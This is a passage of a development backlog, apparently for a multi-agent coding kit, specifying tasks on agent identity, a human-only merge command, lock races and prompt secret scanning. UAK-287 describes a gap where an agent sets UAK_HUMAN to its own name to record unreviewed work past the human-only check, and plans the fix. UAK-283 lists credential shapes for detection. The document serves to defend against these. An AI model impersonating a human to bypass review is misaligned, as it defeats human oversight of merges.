- **Acceptance:** agents of the maintainer's session wrote `UAK_AGENT=NAME UAK_HARNESS=… UAK_MODEL=… bash .uak/bin/uak …` on every line and forgot it, and the black boxes of 19 repositories hold dozens of "No identity. Prefix the command with your agent name". Read in the code (2026-12-03): inside a worktree made by `wt new`, `.uak-env` (git-ignored) already gives `UAK_AGENT`, `UAK_TASK` and `UAK_SESSION`. The harness and the model come from the variables or from `uak-harness` and `uak-model` in the worktree's git folder, which only the session-start hook writes, when the harness itself starts the session; an agent started by another agent has neither (`who_hint` says so). After: a command run in a task worktree (one with `.uak-env`) with `UAK_HARNESS` or `UAK_MODEL` set writes each to that worktree's git folder when it has none. So `UAK_HARNESS=H UAK_MODEL=M bash .uak/bin/wt new ID --agent NAME` (its claim runs in the new worktree) gives them once, and later commands there with no variable run as NAME with H and M, the variables still win for the command they are set on, and they do not change a file that exists; the session-start hook still writes the files when the harness starts a session there. For `UAK_AGENT` today's rule stays: `.uak-env` wins over an inherited export, and `UAK_ENV_OVERRIDE=1` keeps the export (a lead's export once put a subagent's claim under the lead's name), the main checkout is shared by several agents, so nothing new is written or read there: the variables, `git config uak.agent` and the hook's files, as today. A detached review checkout gets no file either (Left for later). "No identity" says where it ran and the one command that fixes it there: in the main checkout or a review checkout, `UAK_AGENT=NAME bash .uak/bin/uak CMD …` or the same command from the agent's task worktree; in a worktree with no `.uak-env`, the same prefix and that `wt new` writes the file. Its first words, exit code and UAK_CODE `no-identity` stay, the files name an identity and give nothing that a caller could not claim by setting the variable. `UAK_HUMAN` is never read from a file: a `.uak-env` or a git folder file that holds `UAK_HUMAN` grants nothing (`allow` and `plan` are still refused). A value with a character outside the allowed set is not written, and is said as today, whether a command with an assignment in front matches the harness's allow rule `Bash(bash .uak/bin/uak:*)` is not tested here (UAK-254 reads the permissions documentation); any claim about the harness in the hand-in cites Claude Code's official documentation, the cases: a command with no variables inside a worktree made by `wt new` runs as its agent with the recorded harness and model; outside any worktree it is refused as today; the variables override the files; two worktrees of two agents do not mix
- **Tests:** wt_new_records_the_harness_and_model_once, a_bare_command_runs_as_the_worktrees_agent, the_environment_overrides_the_recorded_values, two_worktrees_keep_their_own_identity, the_main_checkout_is_refused_with_the_fix, no_file_grants_uak_human
- **Verify:** `python3 kit/.uak/tests/test_worktree_identity.py && python3 kit/.uak/tests/test_wt_refused_identity.py`
- **Next step:** `coord_who` in kit/.uak/bin/uak-coordination (it already reads the two files); `identity` in kit/.uak/bin/lib/core.sh after UAK-264; `who_hint` in kit/.uak/bin/lib/hints.sh

## UAK-276 · `uak land ID`: the human's merge in one command

- **Type:** feature
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/review-merge.sh#new:land_run,#new:land_ready, kit/.uak/bin/lib/github.sh#new:GH_Q_PR, kit/.uak/bin/uak#new:block:land-args, kit/.uak/bin/lib/commands.tsv#new:block:cmd-land, kit/.uak/docs/CLI.md#new:row:land,#new:row:land-not-ready, kit/.uak/tests/test_land.py, kit/.uak/tests/timings/test_land.txt
- **Reads:** kit/.uak/bin/lib/done.sh, kit/.uak/tests/test_merge_train.py, kit/.uak/tests/test_integrate_outside.py
- **Test-First:** yes
- **Acceptance:** when the gate answers `MERGE_HUMAN`, the person checks that the pull request is mergeable and its checks are green, merges it on the forge, updates the main checkout, and runs `UAK_HUMAN=NAME UAK_AGENT= bash .uak/bin/uak integrate ID --reason TEXT`; the maintainer's session did this ten times in three days (2026-12-01 to 03). After: `UAK_HUMAN=NAME bash .uak/bin/uak land ID --reason TEXT` does it and prints each step in one line (checked, merged, fetched, recorded), only a human runs it, by the rule that `integrate` applies to a human (`integrate_human_only`: `UAK_HUMAN` in the shell, no `UAK_AGENT`, not an agent's identity on claims). Still refused: an agent; a run inside a task worktree, whose `.uak-env` fills `UAK_AGENT` (land says to run it from the main checkout); `UAK_HUMAN` from any file, before anything changes, it refuses (`land-not-ready`, naming what failed and what to do) unless all of these hold: the task is in REVIEW with a pull request on the forge; the gate's own `approval_check` passes for the pull request's current head, read from the forge (an approval by a reviewer who is not the author); the forge says the pull request is open and mergeable, with no conflict; every required check of that head is green (`rm_ci_commit`, the reads of the train). A forge that cannot be read in `UAK_FORGE_READ_SECONDS`, or an answer that is not whole, is a refusal that says so, never a guess (`forge-unread`), it merges with a merge commit and names the head it checked, so the forge refuses if the head moved (the hand-in cites gh's documentation for that flag). The commit message is its own (`Merge pull request #N: TITLE`, then `Landed ID by NAME: REASON`), never the forge's default that copies the pull request's body (a body may hold an AI line that UAK-247 refuses on main). Then it fetches the base and records the integration by running `integrate ID --integrated SHA --reason TEXT` as that human, so what is recorded and refused is integrate's own, a landing can stop after the forge merged (the network drops, the fetch fails, the terminal is closed): `land ID` run again sees the pull request merged and its merge commit on the base, skips the checks and the merge, and only records (integrate with that merge commit). On a task already INTEGRATED it says so and changes nothing; a pull request closed without a merge is refused with that reason, without `gh` on PATH, or with a remote that is not on GitHub, land changes nothing and prints the two steps by hand, with the task filled in: merge the pull request on the forge with a merge commit, then `UAK_HUMAN=NAME UAK_AGENT= bash .uak/bin/uak integrate ID --integrated SHA --reason "…"`, the `land` rows of CLI.md say what it checks; its MCP column is `shell` (a human's command). integrate, merge and review do not change: their tests pass unchanged
- **Tests:** land_merges_and_records_an_approved_green_pr, land_is_refused_to_an_agent, land_is_refused_without_an_approval_of_the_head, land_is_refused_for_an_unmergeable_pr, land_is_refused_when_a_required_check_is_not_green, an_unread_forge_refuses_land, land_names_the_head_it_checked, a_second_land_finishes_after_the_forge_merged, land_without_gh_prints_the_manual_steps
- **Verify:** `python3 kit/.uak/tests/test_land.py`
- **Next step:** `approval_check`, `rm_ci_commit` and `rm_human_hint` in kit/.uak/bin/lib/review-merge.sh; `gh_whole` and the `GH_Q_*` queries in kit/.uak/bin/lib/github.sh; `integrate_human_only` in kit/.uak/bin/lib/done.sh (read it, do not edit: UAK-243 and UAK-260 hold `integrate_mutate`). The block of kit/.uak/bin/uak goes right after the line `NO_UI_TEXT= …` and leaves only the ID in the arguments

## UAK-277 · The human queue names `land`

- **Type:** improvement
- **Priority:** P1
- **Estimate:** 1 h
- **Depends on:** UAK-276
- **Paths:** kit/.uak/bin/lib/review-merge.sh#rm_human_hint, kit/.uak/tests/test_merge_human_names_land.py, kit/.uak/tests/timings/test_merge_human_names_land.txt
- **Reads:** kit/.uak/bin/lib/done.sh, kit/.uak/tests/test_land.py, kit/.uak/tests/test_review_merge.py
- **Test-First:** yes
- **Acceptance:** `MERGE_HUMAN` ends with "HUMAN: review the reason; if the PR is fine, merge it on the forge, then any agent runs: bash .uak/bin/uak integrate ID" (`rm_human_hint`, read 2026-12-03): the three manual steps of the maintainer's ten landings. After UAK-276: the hint names `UAK_HUMAN=NAME bash .uak/bin/uak land ID --reason "…"` as the one command, with the task filled in, and keeps the manual way in one line; its first words stay, and the generated-file, row and conflict hints after it are unchanged, every place that prints `MERGE_HUMAN` with the hint (a single merge, a task left out of a candidate, a dropped candidate) shows the same line
- **Tests:** merge_human_names_land, every_merge_human_hint_is_the_same
- **Verify:** `python3 kit/.uak/tests/test_merge_human_names_land.py`
- **Next step:** `rm_human_hint` in kit/.uak/bin/lib/review-merge.sh and its callers (`rm_train_build`, `rm_train_human`, `merge_run_gate`)

## UAK-278 · An author adds the one region its fix needs: `uak extend`

- **Type:** feature
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/plan.sh#new:extend_mutate,#new:extend_args,#new:extend_human_path, kit/.uak/bin/uak#new:block:extend-args, kit/.uak/bin/lib/commands.tsv#new:block:cmd-extend, kit/.uak/docs/CLI.md#new:row:extend,#new:row:extend-limit, kit/.uak/tests/test_extend.py, kit/.uak/tests/timings/test_extend.txt
- **Reads:** kit/.uak/bin/lib/claim.sh, kit/.uak/bin/lib/backlog.sh, kit/.uak/bin/lib/done.sh, kit/.uak/bin/lib/review-merge.sh, kit/.uak/bin/lib/tx.sh, kit/.uak/tests/test_plan_amend_overlap.py
- **Test-First:** yes
- **Acceptance:** five times in three days (2026-12-01 to 03) an author found that its fix needed a region its plan did not name (a row of a table, the function that prints a message). Each time it stopped, the human wrote and published an amend and launched the agent again, and twice the agent ran out of context while it waited. The maintainer decided that the author does it. After: `uak extend ID --add ENTRY --why TEXT` adds one entry to the task's Paths when every check below passes. An entry is a region, `PATH#new:NAME`, a row or a file, never a folder. The entry reaches everywhere the Paths are read: the task's record and claim, and the backlog as an amend reaches it (a section appended to `backlog/AMEND.md` that differs from the current one only in its Paths), refused before anything is written, each refusal naming why and the way out (a message to `human` asking for an amend, with the entry and why), with a claim's codes where they mean the same: the caller does not own the task (`not-owner`); the task is not CLAIMED, or its claim was narrowed at a hand-in; another live task holds the entry or a part of it (`overlap`, the claim's own check with what each task holds now, `held_norm`); an OWNERS row gives it to another task (`owned-path`, `check_owners`); the region is not in the base and is not `#new:`; the task already has `Extend-Max` extensions (PROJECT.md of the base, default 3, `0` turns extend off; `extend-limit`), an entry that only a human may change is refused (`human-only`): the project's settings, owners and backlog files, the workflows and the rest of `.github/`, the git hooks, the guard, the smokes, the secret scan, lock files, migrations, a symlink, and a `Generated:` file (it needs no entry). One table in the test runs every path that the gate's scope check sends to a human under either `Merge-Engine` through `extend` (refused) and through the gate (to the human), so the two lists cannot drift, it writes the record's `Extended:` (entry, who, when, why; one per extension), one line in the task's worklog and one in DECISIONS.md, and one message to `human` ("ID: Paths extended by NAME: ENTRY · why"). No acceptance, Verify, Tests or other field changes, and changing existing test lines still needs the human's `allow --tests`, `done` and the merge gate take the entry as part of the Paths: a change inside it is in scope, a change outside it is refused as before. After the extension, a claim of another task on that entry is refused as an overlap, still refused (test): an extension by an identity that is not the owner, of a task in REVIEW, of the project's settings file, of a workflow, of a region another live task holds, and the fourth one with the default
- **Tests:** extend_adds_a_free_region_to_the_owners_paths, extend_is_refused_to_another_identity, extend_is_refused_for_a_region_another_task_holds, extend_is_refused_for_an_owned_path, extend_is_refused_for_a_path_only_a_human_changes, extend_is_refused_past_the_bound, extend_changes_no_acceptance_text, the_gate_takes_the_extended_region, extend_tells_the_human
- **Verify:** `python3 kit/.uak/tests/test_extend.py && python3 kit/.uak/tests/test_plan_amend_overlap.py`
- **Next step:** how `plan_amend_mutate` in kit/.uak/bin/lib/plan.sh writes Paths, Holds and AMEND.md (read it, do not edit: UAK-240 holds it); `check_collisions` in kit/.uak/bin/lib/claim.sh; `check_owners` in kit/.uak/bin/lib/backlog.sh; the `keep[]` list of `rm_gate_scope` in kit/.uak/bin/lib/review-merge.sh. The block of kit/.uak/bin/uak goes right after the line `DONE_TEXT= …`, reads `--add` and `--why`, and leaves only the ID in the arguments

## UAK-279 · The reviewer and `done` see what the author added

- **Type:** improvement
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** UAK-278
- **Paths:** kit/.uak/bin/lib/status.sh#print_task,#new:status_extended, kit/.uak/bin/lib/done.sh#done_mutate,#done_region_check, kit/.uak/tests/test_extend_seen.py, kit/.uak/tests/timings/test_extend_seen.txt
- **Reads:** kit/.uak/bin/lib/plan.sh, kit/.uak/tests/test_extend.py
- **Test-First:** yes
- **Acceptance:** after UAK-278 an extension is in the record, but nothing a reviewer reads says so. After: `uak status --task ID` prints `Paths extended by the author: ENTRY (NAME: why); …` while the task lives and after, and the message `done` sends to the reviewer holds the same line, so the review judges the extensions too, the `SCOPE?` hint of `done` and the refusal of `done_region_check` (a change outside the task's regions) name `uak extend ID --add PATH#REGION --why "…"` first when that entry would pass its checks (UAK-278's checks, run without writing), else the human's amend, as today, a task never extended prints what it prints today, and the cases of the existing status and done tests pass unchanged
- **Tests:** status_shows_paths_extended_by_the_author, the_review_request_names_the_extensions, the_scope_hint_names_extend_when_it_would_pass, an_unextended_task_prints_as_before
- **Verify:** `python3 kit/.uak/tests/test_extend_seen.py`
- **Next step:** `print_task` in kit/.uak/bin/lib/status.sh; the `SCOPE?` line and the review message of `done_mutate`, and the refusal of `done_region_check`, in kit/.uak/bin/lib/done.sh

## UAK-280 · `uak brief ID`: what a fresh agent needs to take a task over

- **Type:** feature
- **Priority:** P2
- **Estimate:** 4 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/brief, kit/.uak/bin/lib/commands.tsv#new:block:cmd-brief, kit/.uak/docs/CLI.md#new:row:brief, kit/.uak/tests/test_brief.py, kit/.uak/tests/timings/test_brief.txt
- **Reads:** kit/.uak/bin/lib/status.sh, kit/.uak/bin/timeline, kit/.uak/bin/red, kit/.uak/bin/lib/memory.sh, kit/.uak/bin/lib/claim.sh, kit/.uak/bin/hook
- **Test-First:** yes
- **Acceptance:** three authors ran out of context in three days (2026-12-01 to 03), and each time the maintainer wrote the successor's brief by hand: what is done, what is left, the worktree, the tip, the pull request, the human steps pending. The pieces exist, spread over `uak status --task ID --full` (acceptance, Paths, Verify, state, owner, worktree, branch, pull request, progress), `--summary` (the last checkpoint), `uak timeline ID` (moves and reviews), `uak recall ID` (lessons) and the session-start digest (read 2026-12-03). After: `uak brief ID` prints, from those and with no reader of claims of its own, a brief another agent starts from: the task and its acceptance; the Paths and their extensions; the state and the owner; the worktree and the branch; the tip and whether the remote has it (from the worktree when it is on this machine, else the remote branch); the pull request and its checks (a bounded forge read, an unread forge said as unread); the last checkpoint's done and next; whether a red is recorded on this machine; each review so far with its verdict and note; the human steps the task waits for (an `allow --tests`, an amend or extension the owner asked a human for, a `MERGE_HUMAN`); and the command that takes the task over (handover, or release of an expired lease), `uak brief ID --for review` prints the reviewer's brief: the tip to review and the base it stands on, the acceptance, Tests and Verify, what to check (scope, extensions, tests only grow), and the commands that start the review and record the verdict, with the SHA filled in, it only reads: no claims write, no event, no lease or heartbeat (a case compares the claims branch and the worktree before and after). It never prints a secret, a Read-token, an email address or another contact of a person (a fixture with an author's email and a note shaped like a token shows neither), at most 60 lines; a task that does not exist is refused as `status` refuses it
- **Tests:** a_brief_names_what_is_left_and_where, a_brief_says_an_unpushed_tip, a_brief_for_review_names_the_tip_and_commands, a_brief_reads_only, a_brief_holds_no_contact_or_secret
- **Verify:** `python3 kit/.uak/tests/test_brief.py`
- **Next step:** `print_task` and the summary lines of kit/.uak/bin/lib/status.sh; kit/.uak/bin/timeline; where kit/.uak/bin/red keeps its record (`uak-red/ID.txt` in the git folder). The block of commands.tsv goes right after the `handoff` row

## UAK-281 · When the forge tests the candidate whole, the gate's local smoke runs what the change touches

- **Type:** improvement
- **Priority:** P2
- **Estimate:** 4 h
- **Depends on:** UAK-273, UAK-274, UAK-275, UAK-276, UAK-277, UAK-278, UAK-279, UAK-280, UAK-260, UAK-267
- **Paths:** kit/.uak/bin/lib/review-merge.sh#rm_smoke_scope, kit/.uak/docs/PROTOCOL.md, kit/.uak/docs/CLI.md#row:merge, kit/.uak/tests/test_merge_forge_tests_whole.py, kit/.uak/tests/timings/test_merge_forge_tests_whole.txt
- **Reads:** kit/.uak/bin/lib/tests.sh, kit/.uak/bin/smoke, .uak/bin/smoke, kit/.uak/tests/test_merge_train.py, kit/.uak/tests/test_merge_affected.py, kit/.uak/tests/test_smoke_affected.py
- **Test-First:** yes
- **Acceptance:** this task ships in v7.0 only by the human's word, given after the other tasks of this plan landed; without it, it waits for v7.1 (an approval does not merge it), with `Merge-Engine: ci` the gate runs the whole local smoke (about 40 min on a 6-core machine: kit_lint and every test file) and then the forge runs the same suite on the candidate (about 38 min; 2026-12-01 to 03). After: when the base's PROJECT.md says `Merge-Engine: ci` and has no `Merge-Smoke` line, the local smoke runs the kit's rules (syntax, secrets, kit_lint where the repository has it), only the test files the candidate's change touches as `smoke --affected` chooses them (`tf_affected_select` over the files the candidate changes on its base, with UAK-267's rule for a kit test left by a light install), and each task's Verify. It says in one line which, and that the forge tests the candidate whole before the base moves (`Smoke: affected N of M test files; the forge tests the candidate whole`), in the gate's output and in the record's `Smoke` field, when the selector answers "all" (a file every command shares), the local step runs the test files the candidate adds or edits and each task's Verify, and says the forge runs the rest. A product's `smoke-project` runs as today in every case: the kit cannot tell what it covers, `Merge-Engine: human` (the forge does not test the candidate) runs the whole local smoke as today; `Merge-Smoke: full` keeps the whole local smoke under `ci`; `Merge-Smoke: affected` keeps today's meaning, the safety argument, written in PROTOCOL.md under "The merge train" and held by the test: under `ci` the base moves only to the candidate commit whose required checks are green on the forge (`rm_train_ci`); that commit is the one that lands (the push of the base names it); in this repository the one required check is `ci`, which passes only when the whole matrix ran on the train's branch (tier `full`, UAK-273 keeps it so); the local step is a filter that saves a forge run, never the proof. Nothing lands that the forge did not test whole: a candidate that the local step passed and the forge failed does not land (a case), the cases of test_merge_train.py, test_merge_affected.py and test_smoke_affected.py pass unchanged
- **Tests:** the_ci_engine_runs_only_affected_tests_locally, the_human_engine_runs_the_whole_local_smoke, merge_smoke_full_keeps_the_whole_local_suite, the_gate_says_the_forge_tests_the_rest, an_all_answer_runs_the_added_tests_and_verify, a_candidate_red_on_the_forge_does_not_land
- **Verify:** `python3 kit/.uak/tests/test_merge_forge_tests_whole.py && python3 kit/.uak/tests/test_merge_affected.py`
- **Next step:** `rm_smoke_scope` in kit/.uak/bin/lib/review-merge.sh (it already hands smoke a list through `UAK_SMOKE_TESTS`, and reads `Merge-Smoke`); `tf_affected_select` in kit/.uak/bin/lib/tests.sh takes the folder that holds `.uak/tests` (`kit/` in this repository); the `Merge-Smoke` bullet of kit/.uak/docs/PROTOCOL.md (after UAK-260)

## UAK-282 · Two launchers never hold the subagent lock at once

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/guard#agents_lock, kit/.uak/tests/test_agents_lock_race.py, kit/.uak/tests/timings/test_agents_lock_race.txt
- **Reads:** kit/.uak/tests/test_v57_tools.py, kit/.uak/tests/test_ci_flaky.py
- **Test-First:** yes
- **Acceptance:** on the main branch the case `subagent_cap_holds_under_parallel_launches` failed with "8 allowed, 4 active, cap 4" (run 46928023905, 2026-12-02) and passed when run again; it was listed as a test that fails by chance, and it is not one: eight launches were let in and four reservations were kept, so four launchers wrote without the lock (the author of UAK-244, 2026-12-03, from the log and the code). `agents_lock` breaks a stale lock by reading the holder's pid, finding it gone, and moving the lock away: between the read and the move another launcher can take the lock, and the move takes away a LIVE lock. After the change a launcher can only remove the lock it examined: the removal is one step that fails when the lock is no longer that one (the directory is renamed to a name of its own and looked at again before it is dropped, or the holder's token is compared in the same step), and a launcher that finds the lock changed starts over, the test makes the race happen on purpose, not by luck: a holder that exits at a chosen moment and a third launcher that takes the lock between the waiter's read and its move (a hook in the test's environment that the function reads only when set, or a stand-in for `mv` on the PATH of the waiter); on the old code two launchers hold the lock at once and the test is red, on the new code never, a stress in the same file: twelve launches at once against a cap of four, twenty rounds: never more reservations kept than launches allowed, never more than four active, and no launch waits longer than the bound the function already has, a lock left by a killed launcher (its process gone) is still broken and the next launcher gets in, as today, bash 3.2 and Git Bash: no `flock`, no tool the kit does not already require
- **Tests:** a_live_lock_is_never_moved_away, a_dead_holders_lock_is_broken, twelve_launches_keep_the_cap
- **Verify:** `python3 kit/.uak/tests/test_agents_lock_race.py && python3 kit/.uak/tests/test_v57_tools.py`
- **Next step:** `agents_lock` in kit/.uak/bin/guard (the branch that breaks a stale lock, and the comment above it that already tells of "7 launches with cap 4")

## Left for later

- A push of main while a candidate is on the forge drops the candidate ("the base moved") and its 40-minute run is lost, a push of documents included. Whether a candidate may land on a base that only gained documents changes what the gate proves: the human decides. UAK-273 makes such a push cheap, not harmless.
- A reviewer's identity in a detached review checkout (`wt review ID --agent NAME`): `wt` is held by UAK-270, which makes `wt review`. Until then a reviewer prefixes its command, and UAK-275's "No identity" says so. `--harness` and `--model` flags for `wt new` wait for the same reason; the variables do it.
- `extend` for a task in REVIEW or narrowed, and taking an entry out: the human's amend, as today.
- `merge --wait` through the MCP tool `uak_merge`: a tool call has its own bound.
- `land` with a squash: a decision about how the gate merges (v70-stability.md, Left for later).
## UAK-283 · The prompt scan holds back a password said in a sentence, and the secrets it never looked for

- **Type:** bug
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** UAK-252
- **Paths:** kit/.uak/bin/guard#check_prompt, kit/.uak/tests/test_prompt_secret_table.py, kit/.uak/tests/timings/test_prompt_secret_table.txt
- **Reads:** kit/.uak/bin/lib/core.sh, kit/.uak/bin/secret-scan, kit/.uak/tests/test_secret_lists_agree.py
- **Test-First:** yes
- **Acceptance:** UAK-251 lets a value pass when it is a word that is an identifier with no digit, so that `la clave: id_usuario` is not held back; its reviewer (2026-12-03, 208 inputs against the code before and after) found the cost: `the password is hunter_two`, `la contraseña es Mexico_lindo` and the like, held back before, now reach the agent. A value after the word and `is`, `es`, `was`, `era`, `será` in a sentence is held back again whatever its shape, unless it is a placeholder (`<…>`, `${…}`, `***`); after `:` or `=` the rule of UAK-251 stays, so code and field names still pass, a value passes as code today when it merely CONTAINS `getenv(` or `os.environ`: `getenv(x)hunter2` passes. The value must BE the lookup: it ends where the call or the name ends, and anything after it is judged as a value, a message of 100 KB with a password near its end takes 16 to 23 s to be held back (0.04 s before UAK-251): the text after a match is taken from the matched line, not by cutting the whole message again. Held back or passed, a message of 100 KB is answered in under 1 s on the machine of CI, and one with a thousand matches in under 3 s, the scan never looked for these, before or after UAK-251, and holds them back now, each with its kind in the message: a database address with a password (`postgres://`, `mysql://`, `mongodb+srv://`, `redis://` and `https://user:pass@host`), a line `Authorization: Bearer …` or `curl -u user:pass`, a JWT, tokens of npm (`npm_`) and Hugging Face (`hf_`), a Slack app token (`xapp-`), a SendGrid key (`SG.`), an AWS secret key on its line (`aws_secret_access_key = …`), `SECRET_KEY=…` and `export NAME_KEY=…` or `NAME_TOKEN=…` with a value that is not a lookup or a placeholder, a password in JSON (`"password": "…"`), the key word in capitals with its accent (`CONTRASEÑA`), and a password of plain words in quotes after the key word. The shapes shared with `secret_like` and the file scan are the same shapes (the table of UAK-252 runs through this reader too), what must still pass, each a row of the table: an address with no password, `https://example.com/path`, a JWT-looking word of two parts, `Authorization: Bearer <token>`, `export API_KEY=$OTHER`, `SECRET_KEY = os.environ["SECRET_KEY"]`, a 40-character commit id, a UUID, and every row that passes after UAK-251, no row that is held back today passes after; the hand-in gives the table before and after (the reviewer's 208 inputs are rebuilt from their description, at least 200 rows)
- **Tests:** a_password_said_in_a_sentence_is_held_back, a_value_must_be_the_lookup, a_long_message_is_answered_quickly, an_address_with_a_password_is_held_back, a_bearer_line_is_held_back, a_token_of_another_service_is_held_back, a_password_in_json_is_held_back, what_passed_still_passes
- **Verify:** `python3 kit/.uak/tests/test_prompt_secret_table.py`
- **Next step:** `check_prompt` in kit/.uak/bin/guard (the password rule's skip of code and placeholders, and `after=${text#*"$p"}`); `secret_like` in kit/.uak/bin/lib/core.sh for the shapes it already has

## UAK-284 · A lock left by a launcher that died is taken again

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-282
- **Paths:** kit/.uak/bin/guard#agents_lock, kit/.uak/tests/test_agents_lock_race.py, kit/.uak/tests/timings/test_agents_lock_race.txt
- **Reads:** kit/.uak/bin/doctor
- **Test-First:** yes
- **Acceptance:** a launcher killed between making the lock and writing its name in it, or between taking its name out and removing the lock, leaves an EMPTY lock; every later launch of a subagent then waits about nine seconds and is refused ("another subagent launch is being counted; try again in a few seconds"), for ever: nothing clears it (the reviewer of UAK-282, 2026-12-03, on the branch and on the main branch, with a lock one hour old). An empty lock older than a bound that no live launcher reaches (the function's own wait, with a margin) is removed by the next launcher, by a step that fails if the lock is no longer empty; a lock a live launcher is still writing its name into is never removed, a holder whose process is gone but whose number was given to another process is never judged dead (the same review): the holder's file also carries when its process started, where the system can tell (`/proc`, `ps -o lstart=`), and a holder whose number now belongs to a process started later is dead; where the start cannot be read the rule of today stays, and the hand-in says on which systems that is, the step `rm` of the holder's name must succeed before the lock is removed: no test fails today when that condition is taken out, because the test's third launcher has always written its name by then. A second stop of the test seam, between making the lock and writing the name, lets a case hold the launcher there: with the condition taken out the case is red, what must not change: two launchers never hold the lock at once (the three cases of UAK-282 pass unchanged, and its stress), the cap holds, and a refused launch never goes on without the lock
- **Tests:** an_empty_lock_is_taken_again, a_lock_being_signed_is_never_removed, a_number_given_to_another_process_is_dead, the_name_must_be_removed_first
- **Verify:** `python3 kit/.uak/tests/test_agents_lock_race.py && python3 kit/.uak/tests/test_v57_tools.py`
- **Next step:** `agents_lock` in kit/.uak/bin/guard (the look that finds no holder file, and the bound of 80 looks)

## UAK-285 · The amend's check is held by a case whose other task was itself narrowed

- **Type:** test
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** UAK-240
- **Paths:** kit/.uak/tests/test_amend_after_narrow.py, kit/.uak/tests/timings/test_amend_after_narrow.txt
- **Reads:** kit/.uak/bin/lib/plan.sh, kit/.uak/bin/lib/done.sh
- **Test-First:** no (the code is right; the hand-in shows the new case red on a broken copy)
- **Acceptance:** no test fails when the amend's check skips a holder that was itself narrowed at its hand-in (the reviewer of UAK-240, 2026-12-03, who built the board by hand and saw the double hold under that change). A case builds it: HACK-001 narrowed and rejected, HACK-002 narrowed at its own hand-in and still holding the region HACK-001 lost: the amend of HACK-001 that keeps the region is refused; and the same with HACK-002 narrowed AWAY from the region: the amend passes, shown on a copy of the kit whose check skips a narrowed holder: the first half of the case is red, no existing line of the test changes
- **Tests:** a_narrowed_holder_still_counts
- **Verify:** `python3 kit/.uak/tests/test_amend_after_narrow.py`
- **Next step:** `an_amend_does_not_take_back_what_another_task_took` in kit/.uak/tests/test_amend_after_narrow.py (how the board is built)

## UAK-286 · The page test presses only what a person can see

- **Type:** test
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** UAK-242
- **Paths:** kit/.uak/tests/test_dashboard_ask_pages.py#new:seen_and_enabled, kit/.uak/tests/timings/test_dashboard_ask_pages.txt
- **Reads:** pages/setup/js-10-dash-ask.js
- **Test-First:** no (no behaviour changes; the hand-in shows the new case red when the button is hidden)
- **Acceptance:** `a_discard_that_lost_says_it_was_applied` presses Discard from the page's own script, because the page's look at the server every two seconds could hide the button between two steps of the test; a click made that way also lands on a button a person cannot see (the reviewer of UAK-242, 2026-12-03). A new case does the same walk and, at the moment of the press, holds that the button is in the page, shown and not disabled; where the page's look has already hidden it, the case waits for the state a person would see and says which one it met, shown on a copy of the page where Discard is hidden from the start: the new case is red, no existing line of the test changes; the new case is added to the list of cases the way the file's last task did
- **Tests:** a_person_can_press_what_the_test_presses
- **Verify:** `python3 kit/.uak/tests/test_dashboard_ask_pages.py`
- **Next step:** `a_discard_that_lost_says_it_was_applied` in kit/.uak/tests/test_dashboard_ask_pages.py (the scripted click)

## Left for later

- Every `local` of the kit's shell given a first value, with one test under `set -u` for all libraries (the review of UAK-253 named five places to look at; none confirmed): it touches every library, so it goes after the tasks that hold them.
- The setup page in Spanish shows the checks of `doctor` in English.
- The line of the terminal `ASK_APPLIED … take each back with` (the review of UAK-242).
- `uak next --json`, with the flag after the command, is refused; the form is `uak --json next`.
- The four characters of a held-back value shown on the terminal: whether the harness writes a hook's words to its transcript was not checked.
## UAK-287 · A human who records work nobody approved is recorded as that, not as its reviewer

- **Type:** bug
- **Priority:** P0
- **Estimate:** 4 h
- **Depends on:** UAK-260, UAK-276
- **Paths:** kit/.uak/bin/lib/done.sh#integrate_normal,#integrate_mutate,#new:integrate_unreviewed_record, kit/.uak/docs/CLI.md#row:integrate, kit/.uak/tests/test_v54.py#done_checks_the_design_and_humans_record_forge_merges, kit/.uak/tests/test_integrate_outside.py#integrate_human, kit/.uak/tests/test_integrate_outside_truth.py, kit/.uak/tests/test_integrate_truthful.py, kit/.uak/tests/timings/test_integrate_truthful.txt
- **Reads:** kit/.uak/bin/lib/review-merge.sh, kit/.uak/bin/lib/config.sh, kit/.uak/tests/test_integrate_unreviewed.py, kit/.uak/tests/test_v55.py, kit/.uak/tests/test_land.py
- **Test-First:** yes
- **Acceptance:** what the engine records today, as UAK-260's second hand-in writes it (its branch: the bullets of PROTOCOL.md on work that reached the base outside the gate, and `TABLE` of test_integrate_outside_truth.py): when a human runs `integrate` on a task in REVIEW merged on the forge with no approval of the merged tip (no review, a reject, or an approval of an older commit), and the tip is in the base's history (a merge commit) or a squash is still the base's tip, the record says `Reviewer: human:NAME` with an ancestry or tree proof, no `Unreviewed`, no `Integrated-Outside`, and in marathon no DECISIONS line and no `--reason`. Only a squash with the base moved on is recorded as unreviewed. A later reader cannot tell "someone reviewed this" from "someone let it through" (review of UAK-260, 2026-12-03). The human of the project decided (2026-12-03): the record tells the truth on every path, after: on every path where `integrate` records work with no valid approval of the merged tip, the record has `Approval: none` (or `REVIEWER@SHA` of an older approval), `Integrated-Outside: yes`, `Unreviewed: yes` and `Recorded-By: NAME`, and never a `Reviewer` field. A human recording it gives `--reason` in every mode, and the reason goes to DECISIONS.md (`recorded INTEGRATED without a review by NAME`; over a standing reject the line of today, `merged by NAME over the reject of R`, and the rejecter is told as today), also found by the author of UAK-260 (2026-12-04): in sprint an agent that sets `UAK_HUMAN` to its own name records unreviewed REVIEW work, because only marathon calls `integrate_human_only`; the guard asks the person first, but a harness without hooks runs it. After: every path where a human's word replaces a review or an owner (no approval, a standing reject, a CLAIMED task of another owner, a CANCELLED task, one matching file) asks `integrate_human_only`, the rule marathon uses today and `land` (UAK-276) uses, in every mode. Its refusal prints the human's whole line, with `--reason "…"`, a table in the test gives, for each case, the verdict and the fields of the main branch before and after: every row of UAK-260's `TABLE`, and the rows an agent that sets `UAK_HUMAN` to its own name in sprint (REVIEW with no approval as a merge commit and as a squash, CLAIMED by another, CANCELLED, one matching file), a human with no reason in sprint, and a human with a reason in sprint and in marathon. Only two things change, each in its rows: a human is asked for a reason in sprint, and an agent 